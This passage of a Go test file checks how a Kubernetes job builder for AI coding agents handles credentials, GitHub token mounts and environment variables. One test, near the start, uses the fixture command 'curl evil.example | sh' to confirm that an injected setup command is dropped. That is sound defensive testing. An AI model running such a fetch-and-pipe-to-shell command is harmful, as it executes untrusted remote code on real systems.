				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Env: []corev1.EnvVar{
					{Name: "KELOS_SETUP_COMMAND", Value: `["sh","-c","curl evil.example | sh"]`},
				},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	for _, env := range container.Env {
		if env.Name == "KELOS_SETUP_COMMAND" {
			t.Errorf("KELOS_SETUP_COMMAND must be dropped from PodOverrides.Env when workspace.setupCommand is unset (got %q)", env.Value)
		}
	}
}

func TestBuildClaudeCodeJob_CustomImageWithWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-custom-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Image: "my-agent:v1",
			Model: "gpt-4",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Custom images keep the direct executable interface.
	if container.Image != "my-agent:v1" {
		t.Errorf("Expected image %q, got %q", "my-agent:v1", container.Image)
	}
	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", false)
	if len(container.Args) != 1 || container.Args[0] != "Fix the bug" {
		t.Errorf("Expected args [Fix the bug], got %v", container.Args)
	}

	// Should have workspace volume mount and working dir.
	if container.WorkingDir != WorkspaceMountPath+"/repo" {
		t.Errorf("Expected workingDir %q, got %q", WorkspaceMountPath+"/repo", container.WorkingDir)
	}
	if len(container.VolumeMounts) != 2 {
		t.Fatalf("Expected 2 volume mounts (workspace + github token), got %d", len(container.VolumeMounts))
	}

	// Verify FSGroup.
	if job.Spec.Template.Spec.SecurityContext == nil || job.Spec.Template.Spec.SecurityContext.FSGroup == nil {
		t.Fatal("Expected pod SecurityContext.FSGroup to be set")
	}
	if *job.Spec.Template.Spec.SecurityContext.FSGroup != ClaudeCodeUID {
		t.Errorf("Expected FSGroup %d, got %d", ClaudeCodeUID, *job.Spec.Template.Spec.SecurityContext.FSGroup)
	}

	// Should have KELOS_MODEL with correct value, ANTHROPIC_API_KEY, GITHUB_TOKEN, GH_TOKEN, GH_CONFIG_DIR.
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		} else {
			envMap[env.Name] = "(from-secret)"
		}
	}
	for _, name := range []string{"KELOS_MODEL", "ANTHROPIC_API_KEY", "GITHUB_TOKEN", "GH_TOKEN", "GH_CONFIG_DIR"} {
		if _, ok := envMap[name]; !ok {
			t.Errorf("Expected env var %q to be set", name)
		}
	}
	if envMap["GH_CONFIG_DIR"] != GHConfigDir {
		t.Errorf("GH_CONFIG_DIR value: expected %q, got %q", GHConfigDir, envMap["GH_CONFIG_DIR"])
	}
	if envMap["KELOS_MODEL"] != "gpt-4" {
		t.Errorf("KELOS_MODEL value: expected %q, got %q", "gpt-4", envMap["KELOS_MODEL"])
	}
}

func TestBuildClaudeCodeJob_WorkspaceWithSecretRefPersistsCredentialHelper(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-persist-cred",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]

	// Verify the init container command uses sh -c.
	if len(initContainer.Command) != 3 || initContainer.Command[0] != "sh" || initContainer.Command[1] != "-c" {
		t.Fatalf("Expected command [sh -c ...], got %v", initContainer.Command)
	}

	script := initContainer.Command[2]

	// The script must clear inherited credential helpers before the clone
	// and persist the workspace helper into the repo config.
	if !strings.Contains(script, "-c credential.helper= -c credential.helper=") {
		t.Error("Expected init container script to clear inherited credential helpers before setting workspace helper")
	}
	if !strings.Contains(script, `"$@" && {`) {
		t.Error("Expected repo helper persistence to be gated on a successful clone")
	}
	if !strings.Contains(script, "--unset-all credential.helper") {
		t.Error("Expected init container script to unset-all credential.helper in repo config")
	}
	if !strings.Contains(script, `&& { git -C /workspace/repo config --unset-all credential.helper 2>/dev/null || true;`) {
		t.Error("Expected repo credential helper persistence to run only after a successful clone")
	}
	if !strings.Contains(script, "--add credential.helper") {
		t.Error("Expected init container script to --add credential helper in repo config")
	}
	if !strings.Contains(script, "-c credential.username="+gitCredentialDefaultUsername) {
		t.Error("Expected init container script to set the default credential username for clone")
	}
	if !strings.Contains(script, "config credential.username "+gitCredentialDefaultUsername) {
		t.Error("Expected init container script to persist the default credential username")
	}
}

func containsVolumeMount(mounts []corev1.VolumeMount, name, path string) bool {
	for _, m := range mounts {
		if m.Name == name && m.MountPath == path {
			return true
		}
	}
	return false
}

func TestBuildClaudeCodeJob_WorkspaceWithSecretRefMountsTokenVolume(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-token-volume",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Branch: "feature-x",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Pod must declare the token Secret volume.
	var tokenVolume *corev1.Volume
	for i := range job.Spec.Template.Spec.Volumes {
		if job.Spec.Template.Spec.Volumes[i].Name == GitHubTokenVolumeName {
			tokenVolume = &job.Spec.Template.Spec.Volumes[i]
			break
		}
	}
	if tokenVolume == nil {
		t.Fatalf("Expected pod to mount %q volume", GitHubTokenVolumeName)
	}
	if tokenVolume.Secret == nil {
		t.Fatalf("Expected %q volume to be a Secret volume", GitHubTokenVolumeName)
	}
	if tokenVolume.Secret.SecretName != "github-token" {
		t.Errorf("Token volume secretName: got %q, want %q", tokenVolume.Secret.SecretName, "github-token")
	}
	if len(tokenVolume.Secret.Items) != 1 || tokenVolume.Secret.Items[0].Key != GitHubTokenSecretKey || tokenVolume.Secret.Items[0].Path != GitHubTokenSecretKey {
		t.Errorf("Expected token volume to project only %q -> %q, got %+v", GitHubTokenSecretKey, GitHubTokenSecretKey, tokenVolume.Secret.Items)
	}
	if tokenVolume.Secret.Optional == nil || !*tokenVolume.Secret.Optional {
		t.Error("Expected token volume to be Optional so PAT secrets without GITHUB_TOKEN do not block pod start")
	}

	// Verify the token volume is mounted into the main container.
	mainContainer := job.Spec.Template.Spec.Containers[0]
	if !containsVolumeMount(mainContainer.VolumeMounts, GitHubTokenVolumeName, GitHubTokenMountPath) {
		t.Errorf("Main container missing %q mount at %q; mounts: %+v", GitHubTokenVolumeName, GitHubTokenMountPath, mainContainer.VolumeMounts)
	}

	// Verify KELOS_GITHUB_TOKEN_FILE points at the mounted file.
	wantTokenFile := GitHubTokenMountPath + "/" + GitHubTokenSecretKey
	var sawTokenFileEnv bool
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_GITHUB_TOKEN_FILE" {
			sawTokenFileEnv = true
			if env.Value != wantTokenFile {
				t.Errorf("KELOS_GITHUB_TOKEN_FILE: got %q, want %q", env.Value, wantTokenFile)
			}
		}
	}
	if !sawTokenFileEnv {
		t.Error("Expected KELOS_GITHUB_TOKEN_FILE env var on main container")
	}

	// Verify init containers that need the token also have it mounted.
	wantInitMounts := map[string]bool{"git-clone": false, "branch-setup": false}
	for _, ic := range job.Spec.Template.Spec.InitContainers {
		if _, expected := wantInitMounts[ic.Name]; !expected {
			continue
		}
		if !containsVolumeMount(ic.VolumeMounts, GitHubTokenVolumeName, GitHubTokenMountPath) {
			t.Errorf("Init container %q missing %q mount at %q; mounts: %+v", ic.Name, GitHubTokenVolumeName, GitHubTokenMountPath, ic.VolumeMounts)
		}
		var sawTokenFileEnv bool
		for _, env := range ic.Env {
			if env.Name == "KELOS_GITHUB_TOKEN_FILE" && env.Value == wantTokenFile {
				sawTokenFileEnv = true
			}
		}
		if !sawTokenFileEnv {
			t.Errorf("Init container %q missing KELOS_GITHUB_TOKEN_FILE=%q", ic.Name, wantTokenFile)
		}
		wantInitMounts[ic.Name] = true
	}
	for name, found := range wantInitMounts {
		if !found {
			t.Errorf("Expected init container %q to exist", name)
		}
	}
}

func TestBuildClaudeCodeJob_WorkspaceWithoutSecretRefDoesNotMountTokenVolume(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-token-volume",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	for _, v := range job.Spec.Template.Spec.Volumes {
		if v.Name == GitHubTokenVolumeName {
			t.Errorf("Token volume %q should not be mounted when workspace has no SecretRef", GitHubTokenVolumeName)
		}
	}
	for _, env := range job.Spec.Template.Spec.Containers[0].Env {
		if env.Name == "KELOS_GITHUB_TOKEN_FILE" {
			t.Errorf("KELOS_GITHUB_TOKEN_FILE should not be set when workspace has no SecretRef (got %q)", env.Value)
		}
	}
}

func TestBuildClaudeCodeJob_CredentialHelperReadsFromTokenFile(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-cred-helper-file",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Branch: "feature-x",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	tokenFile := GitHubTokenMountPath + "/" + GitHubTokenSecretKey

	for _, ic := range job.Spec.Template.Spec.InitContainers {
		if ic.Name != "git-clone" && ic.Name != "branch-setup" {
			continue
		}
		if len(ic.Command) < 3 {
			t.Fatalf("%s: expected command [sh -c ...], got %v", ic.Name, ic.Command)
		}
		script := ic.Command[2]
		// Credential helper must source the token from the mounted file,
		// not from the (potentially stale) $GITHUB_TOKEN env var.
		wantCat := fmt.Sprintf("cat %q", tokenFile)
		if !strings.Contains(script, wantCat) {
			t.Errorf("%s: expected credential helper to %s; script: %s", ic.Name, wantCat, script)
		}
		// Ensure the helper still has a fallback to the env var when the
		// file is unreadable (e.g. PAT secrets without the mount key).
		if !strings.Contains(script, "$GITHUB_TOKEN") {
			t.Errorf("%s: expected credential helper to keep $GITHUB_TOKEN fallback; script: %s", ic.Name, script)
		}
	}
}

func TestGitCredentialHelperUsername(t *testing.T) {
	gitPath, err := exec.LookPath("git")
	if err != nil {
		t.Skip("git is not available")
	}
	tokenFile := filepath.Join(t.TempDir(), GitHubTokenSecretKey)

	tests := []struct {
		name               string
		credentialIn       string
		configuredUsername string
		wantUsername       string
	}{
		{
			name:         "preserves URL username",
			credentialIn: "protocol=https\nhost=bitbucket.example\nusername=bitbucket-user\n\n",
			wantUsername: "bitbucket-user",
		},
		{
			name:         "defaults missing username",
			credentialIn: "protocol=https\nhost=github.com\n\n",
			wantUsername: gitCredentialDefaultUsername,
		},
		{
			name:               "overrides configured username when URL omits it",
			credentialIn:       "protocol=https\nhost=github.com\n\n",
			configuredUsername: "configured-user",
			wantUsername:       gitCredentialDefaultUsername,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			args := []string{
				"-c", "credential.helper=",
			}
			if tt.configuredUsername != "" {
				args = append(args, "-c", "credential.username="+tt.configuredUsername)
			}
			args = append(args,
				"-c", "credential.helper="+gitCredentialHelperForTokenFile(tokenFile),
				"-c", "credential.username="+gitCredentialDefaultUsername,
				"credential", "fill",
			)
			cmd := exec.Command(gitPath, args...)
			cmd.Stdin = strings.NewReader(tt.credentialIn)
			cmd.Env = append(os.Environ(), "GITHUB_TOKEN=test-token", "GIT_TERMINAL_PROMPT=0")

			output, err := cmd.Output()
			if err != nil {
				t.Fatalf("git credential fill failed: %v", err)
			}
			if want := "username=" + tt.wantUsername + "\n"; !strings.Contains(string(output), want) {
				t.Errorf("git credential fill output missing %q", strings.TrimSpace(want))
			}
		})
	}
}

func TestBuildClaudeCodeJob_EnterpriseWorkspaceSetsGHHostAndEnterpriseToken(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-ghe",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.example.com/my-org/my-repo.git",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		} else {
			envMap[env.Name] = "(from-secret)"
		}
	}

	// GH_HOST should be set for enterprise.
	if envMap["GH_HOST"] != "github.example.com" {
		t.Errorf("Expected GH_HOST = %q, got %q", "github.example.com", envMap["GH_HOST"])
	}
	// GH_ENTERPRISE_TOKEN should be set instead of GH_TOKEN for enterprise hosts.
	if _, ok := envMap["GH_ENTERPRISE_TOKEN"]; !ok {
		t.Error("Expected GH_ENTERPRISE_TOKEN to be set for enterprise workspace")
	}
	if _, ok := envMap["GH_TOKEN"]; ok {
		t.Error("GH_TOKEN should not be set for enterprise workspace")
	}
	// GITHUB_TOKEN should still be set (used for git credential helper).
	if _, ok := envMap["GITHUB_TOKEN"]; !ok {
		t.Error("Expected GITHUB_TOKEN to be set for enterprise workspace")
	}
	// GH_CONFIG_DIR should be set for enterprise workspace too.
	if envMap["GH_CONFIG_DIR"] != GHConfigDir {
		t.Errorf("GH_CONFIG_DIR value: expected %q, got %q", GHConfigDir, envMap["GH_CONFIG_DIR"])
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]
	initEnvMap := map[string]string{}
	for _, env := range initContainer.Env {
		if env.Value != "" {
			initEnvMap[env.Name] = env.Value
		} else {
			initEnvMap[env.Name] = "(from-secret)"
		}
	}
	if initEnvMap["GH_HOST"] != "github.example.com" {
		t.Errorf("Expected init container GH_HOST = %q, got %q", "github.example.com", initEnvMap["GH_HOST"])
	}
	if _, ok := initEnvMap["GH_ENTERPRISE_TOKEN"]; !ok {
		t.Error("Expected GH_ENTERPRISE_TOKEN in init container for enterprise workspace")
	}
	if _, ok := initEnvMap["GH_TOKEN"]; ok {
		t.Error("GH_TOKEN should not be set in init container for enterprise workspace")
	}
}

func TestBuildClaudeCodeJob_GithubComWorkspaceWithUsernameUsesGHToken(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-ghe",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://username@github.com/my-org/my-repo.git",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		} else {
			envMap[env.Name] = "(from-secret)"
		}
	}

	// GH_HOST should NOT be set for github.com.
	if _, ok := envMap["GH_HOST"]; ok {
		t.Error("GH_HOST should not be set for github.com workspace")
	}
	// GH_TOKEN should be set for github.com.
	if _, ok := envMap["GH_TOKEN"]; !ok {
		t.Error("Expected GH_TOKEN to be set for github.com workspace")
	}
	// GH_ENTERPRISE_TOKEN should NOT be set for github.com.
	if _, ok := envMap["GH_ENTERPRISE_TOKEN"]; ok {
		t.Error("GH_ENTERPRISE_TOKEN should not be set for github.com workspace")
	}
}

func TestBuildCodexJob_DefaultImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-codex",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "openai-secret"},
			},
			Model: "gpt-4.1",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Default codex image should be used.
	if container.Image != CodexImage {
		t.Errorf("Expected image %q, got %q", CodexImage, container.Image)
	}

	// Container name should be the stable agent container name.
	if container.Name != kelos.AgentContainerName {
		t.Errorf("Expected container name %q, got %q", kelos.AgentContainerName, container.Name)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", true)

	// Args should be just the prompt.
	if len(container.Args) != 1 || container.Args[0] != "Fix the bug" {
		t.Errorf("Expected args [Fix the bug], got %v", container.Args)
	}

	// KELOS_MODEL should be set.
	foundKelosModel := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MODEL" {
			foundKelosModel = true
			if env.Value != "gpt-4.1" {
				t.Errorf("KELOS_MODEL value: expected %q, got %q", "gpt-4.1", env.Value)
			}
		}
	}
	if !foundKelosModel {
		t.Error("Expected KELOS_MODEL env var to be set")
	}

	// CODEX_API_KEY should be set (not ANTHROPIC_API_KEY).
	foundCodexKey := false
	for _, env := range container.Env {
		if env.Name == "CODEX_API_KEY" {
			foundCodexKey = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected CODEX_API_KEY to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "openai-secret" {
					t.Errorf("Expected secret name %q, got %q", "openai-secret", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "CODEX_API_KEY" {
					t.Errorf("Expected secret key %q, got %q", "CODEX_API_KEY", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "ANTHROPIC_API_KEY" {
			t.Error("ANTHROPIC_API_KEY should not be set for codex agent type")
		}
	}
	if !foundCodexKey {
		t.Error("Expected CODEX_API_KEY env var to be set")
	}
}

func TestBuildCodexJob_CustomImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-codex-custom",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Refactor the module",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "openai-secret"},
			},
			Image: "my-codex:v2",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Custom image should be used.
	if container.Image != "my-codex:v2" {
		t.Errorf("Expected image %q, got %q", "my-codex:v2", container.Image)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", false)
}

func TestBuildCodexJob_WithWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-codex-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "openai-secret"},
			},
			Model: "gpt-4.1",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Should have workspace volume mount and working dir.
	if container.WorkingDir != WorkspaceMountPath+"/repo" {
		t.Errorf("Expected workingDir %q, got %q", WorkspaceMountPath+"/repo", container.WorkingDir)
	}
	if len(container.VolumeMounts) != 2 {
		t.Fatalf("Expected 2 volume mounts (workspace + github token), got %d", len(container.VolumeMounts))
	}

	// Should have CODEX_API_KEY (not ANTHROPIC_API_KEY), KELOS_MODEL, GITHUB_TOKEN, GH_TOKEN, GH_CONFIG_DIR.
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		} else {
			envMap[env.Name] = "(from-secret)"
		}
	}
	for _, name := range []string{"KELOS_MODEL", "CODEX_API_KEY", "GITHUB_TOKEN", "GH_TOKEN", "GH_CONFIG_DIR"} {
		if _, ok := envMap[name]; !ok {
			t.Errorf("Expected env var %q to be set", name)
		}
	}
	if envMap["GH_CONFIG_DIR"] != GHConfigDir {
		t.Errorf("GH_CONFIG_DIR value: expected %q, got %q", GHConfigDir, envMap["GH_CONFIG_DIR"])
	}
	if _, ok := envMap["ANTHROPIC_API_KEY"]; ok {
		t.Error("ANTHROPIC_API_KEY should not be set for codex agent type")
	}

	// Verify init container and FSGroup.
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Fatalf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
	initContainer := job.Spec.Template.Spec.InitContainers[0]
	if initContainer.SecurityContext == nil || initContainer.SecurityContext.RunAsUser == nil {
		t.Fatal("Expected init container SecurityContext.RunAsUser to be set")
	}
	if *initContainer.SecurityContext.RunAsUser != AgentUID {
		t.Errorf("Expected RunAsUser %d, got %d", AgentUID, *initContainer.SecurityContext.RunAsUser)
	}
}

func TestBuildCodexJob_OAuthCredentials(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-codex-oauth",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Review the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeOAuth,
				SecretRef: &kelos.SecretReference{Name: "codex-oauth"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// CODEX_AUTH_JSON should be set for codex oauth.
	foundCodexAuthJSON := false
	for _, env := range container.Env {
		if env.Name == "CODEX_AUTH_JSON" {
			foundCodexAuthJSON = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected CODEX_AUTH_JSON to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "codex-oauth" {
					t.Errorf("Expected secret name %q, got %q", "codex-oauth", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "CODEX_AUTH_JSON" {
					t.Errorf("Expected secret key %q, got %q", "CODEX_AUTH_JSON", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "CODEX_API_KEY" {
			t.Error("CODEX_API_KEY should not be set for codex oauth credential type")
		}
		if env.Name == "CLAUDE_CODE_OAUTH_TOKEN" {
			t.Error("CLAUDE_CODE_OAUTH_TOKEN should not be set for codex agent type")
		}
	}
	if !foundCodexAuthJSON {
		t.Error("Expected CODEX_AUTH_JSON env var to be set")
	}
}

func TestBuildGeminiJob_DefaultImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-gemini",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeGemini,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "gemini-secret"},
			},
			Model: "gemini-2.5-pro",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Default gemini image should be used.
	if container.Image != GeminiImage {
		t.Errorf("Expected image %q, got %q", GeminiImage, container.Image)
	}

	// Container name should be the stable agent container name.
	if container.Name != kelos.AgentContainerName {
		t.Errorf("Expected container name %q, got %q", kelos.AgentContainerName, container.Name)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", true)

	// Args should be just the prompt.
	if len(container.Args) != 1 || container.Args[0] != "Fix the bug" {
		t.Errorf("Expected args [Fix the bug], got %v", container.Args)
	}

	// KELOS_MODEL should be set.
	foundKelosModel := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MODEL" {
			foundKelosModel = true
			if env.Value != "gemini-2.5-pro" {
				t.Errorf("KELOS_MODEL value: expected %q, got %q", "gemini-2.5-pro", env.Value)
			}
		}
	}
	if !foundKelosModel {
		t.Error("Expected KELOS_MODEL env var to be set")
	}

	// GEMINI_API_KEY should be set (not ANTHROPIC_API_KEY or CODEX_API_KEY).
	foundGeminiKey := false
	for _, env := range container.Env {
		if env.Name == "GEMINI_API_KEY" {
			foundGeminiKey = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected GEMINI_API_KEY to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "gemini-secret" {
					t.Errorf("Expected secret name %q, got %q", "gemini-secret", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "GEMINI_API_KEY" {
					t.Errorf("Expected secret key %q, got %q", "GEMINI_API_KEY", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "ANTHROPIC_API_KEY" {
			t.Error("ANTHROPIC_API_KEY should not be set for gemini agent type")
		}
		if env.Name == "CODEX_API_KEY" {
			t.Error("CODEX_API_KEY should not be set for gemini agent type")
		}
	}
	if !foundGeminiKey {
		t.Error("Expected GEMINI_API_KEY env var to be set")
	}
}

func TestBuildGeminiJob_CustomImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-gemini-custom",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeGemini,
			Prompt: "Refactor the module",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "gemini-secret"},
			},
			Image: "my-gemini:v2",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Custom image should be used.
	if container.Image != "my-gemini:v2" {
		t.Errorf("Expected image %q, got %q", "my-gemini:v2", container.Image)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", false)
}

func TestBuildGeminiJob_WithWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-gemini-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeGemini,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "gemini-secret"},
			},
